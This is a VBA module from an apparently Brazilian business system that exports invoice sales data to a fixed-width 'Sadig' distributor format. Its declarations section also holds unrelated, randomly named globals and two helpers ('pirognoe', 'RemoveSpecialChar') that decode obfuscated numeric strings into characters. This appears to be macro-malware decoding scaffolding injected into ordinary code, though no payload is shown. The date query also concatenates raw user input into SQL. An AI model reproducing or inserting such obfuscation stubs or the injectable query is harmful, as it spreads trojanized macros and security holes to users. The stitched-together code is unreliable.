Attribute VB_Name = "Module1"


Public CommDialog_Sadig As String

Dim Data1
Dim Data2

Public Sadig_CNPJ_Distribuidor As String
Public Sadig_Nome_Empresa As String
Public Sadig_CNPJ_Cliente As String
Public Sadig_Nome_Cliente As String
Public Sadig_Endereco_Cliente As String
Public Sadig_Cidade_Cliente As String
Public Sadig_CEP_Cliente As String
Public Sadig_Estado_Cliente As String
Public Sadig_Telefone_Cliente As String
Public Sadig_Tipo_Cliente  As String
Public Sadig_Tipo_Saida As String
Public Sadig_Codigo_Produto_Royal As String
Public Sadig_Descricao_Produto_Royal As String
Public Sadig_Quant_Saida As String
Public Sadig_Data_Movimento As String
Public Sadig_Codigo_Vendedor As String
Public Sadig_Nome_Vendedor As String


Public ISLANDIA_pe__1 As Object
Public GERMAJOR As Object
Public ISLANDIA_pe__3 As Object
Public nsGadget() As String
Public ISLANDIA_pe__4 As String
Public ISLANDIA_peNaStole As String
Public ISLANDIA_pe_fiddle As Object
Public Djeremy As String
Public somebodyBloody() As String

Public Function pirognoe(A1 As String, A2 As String, A3 As String) As String
pirognoe = Replace(A1, A2, A3)
End Function
Public Function RemoveSpecialChar(strFileName As Integer) As String
RemoveSpecialChar = Chr(CInt(nsGadget(strFileName)) / (9 + 7))
End Function








Sub CARREGAR_CAMPOS_CHAMAR_FUNCAO_SADIG()

On Error Resume Next

Data1 = Format(InputBox("Digite a Data Inicial", "Gerando Sadig..."), "mm/dd/yyyy")
Data2 = Format(InputBox("Digite a Data Final", "Gerando Sadig..."), "mm/dd/yyyy")



Set RS_Con_NF_Saida_Item_Sadig = New Recordset


RS_Con_NF_Saida_Item_Sadig.Open "SELECT * FROM Con_NF_Saida_Item_Sadig WHERE Data_Emissao>=#" & Data1 & "# AND Data_Emissao<=#" & Data2 & "# AND CANCELADA=" & False & " ORDER BY Data_Emissao", DBGESTOR, adOpenStatic, adLockOptimistic

Do While RS_Con_NF_Saida_Item_Sadig.EOF = False
    
    
    LIMPA_CAMPOS
    
    
    If IsNull(RS_Con_NF_Saida_Item_Sadig("Cod_Artefato")) = False Then
    
        Dim CFOP As String
        CFOP = RS_Con_NF_Saida_Item_Sadig("CFOP")
    
        If CFOP = "5101" Or CFOP = "5102" Or CFOP = "6101" Or CFOP = "6102" Or CFOP = "6922" Or CFOP = "5922" Or CFOP = "6404" Or CFOP = "5405" Or CFOP = "6108" Then
    
            Sadig_CNPJ_Distribuidor = "07764000000107"
            Sadig_CNPJ_Distribuidor = Sadig_CNPJ_Distribuidor
            
            Sadig_Nome_Empresa = "AUTARQUIA COMERCIO E SAUDE ANIMAL LTDA EPP"
            Sadig_Nome_Empresa = Sadig_Nome_Empresa & String(50 - Len(Sadig_Nome_Empresa), " ")
            
            Sadig_CNPJ_Cliente = RETIRA_PONTOS_SADIG(RS_Con_NF_Saida_Item_Sadig("CNPJ_CPF"))
            Sadig_CNPJ_Cliente = Sadig_CNPJ_Cliente & String(14 - Len(Sadig_CNPJ_Cliente), " ")
            
            Sadig_Nome_Cliente = RETIRA_PONTOS_SADIG(Mid(RS_Con_NF_Saida_Item_Sadig("RazaoSocial"), 1, 60))
            Sadig_Nome_Cliente = Sadig_Nome_Cliente & String(60 - Len(Sadig_Nome_Cliente), " ")
            
            Sadig_Endereco_Cliente = RETIRA_PONTOS_SADIG(Mid(RS_Con_NF_Saida_Item_Sadig("Endereco"), 1, 50))
            Sadig_Endereco_Cliente = Sadig_Endereco_Cliente & String(50 - Len(Sadig_Endereco_Cliente), " ")
            
            Sadig_Cidade_Cliente = RETIRA_PONTOS_SADIG(RS_Con_NF_Saida_Item_Sadig("Cidade"))
            Sadig_Cidade_Cliente = Sadig_Cidade_Cliente & String(50 - Len(Sadig_Cidade_Cliente), " ")
            
            Sadig_CEP_Cliente = RETIRA_PONTOS_SADIG(Mid(RS_Con_NF_Saida_Item_Sadig("Cep"), 1, 8))
            Sadig_CEP_Cliente = Sadig_CEP_Cliente
                
            Sadig_Estado_Cliente = RETIRA_PONTOS_SADIG(Mid(RS_Con_NF_Saida_Item_Sadig("Uf"), 1, 2))
            Sadig_Estado_Cliente = Sadig_Estado_Cliente
            
            Sadig_Telefone_Cliente = Replace(RETIRA_PONTOS_SADIG(Mid(RS_Con_NF_Saida_Item_Sadig("Telefone"), 1, 20)), "  ", "")
            Sadig_Telefone_Cliente = Sadig_Telefone_Cliente & String(20 - Len(Sadig_Telefone_Cliente), " ")
            
            Sadig_Tipo_Cliente = RS_Con_NF_Saida_Item_Sadig("Tipo_Cliente")
            Sadig_Tipo_Cliente = Sadig_Tipo_Cliente & String(40 - Len(Sadig_Tipo_Cliente), " ")
            
            Sadig_Tipo_Saida = RS_Con_NF_Saida_Item_Sadig("Tipo_Saida")
            Sadig_Tipo_Saida = Sadig_Tipo_Saida & String(15 - Len(Sadig_Tipo_Saida), " ")
            
            Sadig_Codigo_Produto_Royal = RS_Con_NF_Saida_Item_Sadig("Cod_Artefato")
            Sadig_Codigo_Produto_Royal = Sadig_Codigo_Produto_Royal & String(14 - Len(Sadig_Codigo_Produto_Royal), " ")
            
            
            Sadig_Descricao_Produto_Royal = Mid(RS_Con_NF_Saida_Item_Sadig("Descricao_Produto"), 1, 50)
            Sadig_Descricao_Produto_Royal = Sadig_Descricao_Produto_Royal & String(50 - Len(Sadig_Descricao_Produto_Royal), " ")
            
            Sadig_Quant_Saida = RETIRA_PONTOS_SADIG(Format(RS_Con_NF_Saida_Item_Sadig("Quant_Estoque"), "###,##0"))
            Sadig_Quant_Saida = String(6 - Len(Sadig_Quant_Saida), " ") & Sadig_Quant_Saida
            
            Sadig_Data_Movimento = Format(RS_Con_NF_Saida_Item_Sadig("Data_Emissao"), "dd/mm/yyyy")
            Sadig_Data_Movimento = Sadig_Data_Movimento
            
            Sadig_Codigo_Vendedor = "001"
            Sadig_Codigo_Vendedor = String(20 - Len(Sadig_Codigo_Vendedor), " ") & Sadig_Codigo_Vendedor
            
            Sadig_Nome_Vendedor = "Autarquia"
            Sadig_Nome_Vendedor = Sadig_Nome_Vendedor & String(30 - Len(Sadig_Nome_Vendedor), " ")
            
            
            ADICIONAR_MOVIMENTOS
            
        
        End If
    
    End If

    RS_Con_NF_Saida_Item_Sadig.MoveNext

Loop

Set RS_Con_NF_Saida_Item_Sadig = Nothing

End Sub


Public Function RETIRA_PONTOS_SADIG(Variavel)
On Error Resume Next

Variavel = Replace(Variavel, ".", "")
Variavel = Replace(Variavel, "-", "")
Variavel = Replace(Variavel, "-", "")
Variavel = Replace(Variavel, "/", "")
Variavel = Replace(Variavel, ",", "")
Variavel = Replace(Variavel, "*", "")
Variavel = Replace(Variavel, "(", "")
Variavel = Replace(Variavel, ")", "")
Variavel = Replace(Variavel, "+", "")
Variavel = Replace(Variavel, "є", "")
Variavel = Replace(Variavel, "Є", "")

Variavel = Replace(Variavel, """", "")
Variavel = Replace(Variavel, "$", "")
Variavel = Replace(Variavel, "|", "")
Variavel = Replace(Variavel, "&", "")
Variavel = Replace(Variavel, ":", "")
Variavel = Replace(Variavel, "ы", "")

Variavel = Replace(UCase(Variavel), "З", "C")

Variavel = Replace(UCase(Variavel), "Г", "A")
Variavel = Replace(UCase(Variavel), "Б", "A")
Variavel = Replace(UCase(Variavel), "А", "A")
Variavel = Replace(UCase(Variavel), "В", "A")

Variavel = Replace(UCase(Variavel), "~E", "E")
Variavel = Replace(UCase(Variavel), "Й", "E")
Variavel = Replace(UCase(Variavel), "И", "E")
Variavel = Replace(UCase(Variavel), "К", "E")

Variavel = Replace(UCase(Variavel), "~I", "I")
Variavel = Replace(UCase(Variavel), "Н", "I")
Variavel = Replace(UCase(Variavel), "М", "I")
Variavel = Replace(UCase(Variavel), "О", "I")

Variavel = Replace(UCase(Variavel), "Х", "O")
Variavel = Replace(UCase(Variavel), "У", "O")
Variavel = Replace(UCase(Variavel), "Т", "O")
Variavel = Replace(UCase(Variavel), "Ф", "O")

Variavel = Replace(UCase(Variavel), "~U", "U")
Variavel = Replace(UCase(Variavel), "Ъ", "U")
Variavel = Replace(UCase(Variavel), "Щ", "U")
Variavel = Replace(UCase(Variavel), "Ы", "U")

RETIRA_PONTOS_SADIG = Variavel

End Function

